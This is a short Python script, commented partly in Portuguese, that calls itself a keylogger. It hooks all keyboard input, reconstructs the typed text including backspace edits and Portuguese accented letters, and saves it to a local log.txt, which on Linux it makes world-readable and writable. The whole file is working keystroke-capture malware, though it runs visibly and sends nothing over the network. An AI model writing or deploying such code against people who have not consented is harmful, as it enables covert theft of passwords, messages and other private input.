import keyboard
import os
import sys

#Creates a Log file to keep record of what was pressed
current_dir = os.path.dirname(os.path.abspath(__file__))
log_path = os.path.join(current_dir, "log.txt")

buffer = []

def update_log():
    try:
        
        with open(log_path, "w") as f:
            f.write("".join(buffer))
        
        
        if os.name == 'posix': #Check if it is Linux to update permissions
            os.chmod(log_path, 0o666)
    except Exception as e:
        print(f"Erro ao gravar: {e}")

def on_key_event(event):
    global buffer
    if event.event_type == 'down':
        
        # When backspace is pressed deletes the last key pressed
        if event.name == 'backspace':
            if len(buffer) > 0:
                buffer.pop()
        
        # Space and Enter Treatment 
        elif event.name == 'space':
            buffer.append(' ')
        elif event.name == 'enter':
            buffer.append('\n')
            
        # Capital Letter Treatment
        elif len(event.name) == 1:
            buffer.append(event.name)
            
        # Treatment of case sensitive PT-PT layout
        elif event.name in ['ç', 'ã', 'é', 'à', 'ó']:
            buffer.append(event.name)

        update_log()

# Inicial Reset
if os.path.exists(log_path):
    os.remove(log_path)
buffer = []

print("Keylogger Ativo ...")
print("Pressione ESC para sair.")

keyboard.hook(on_key_event)
keyboard.wait('esc')

update_log()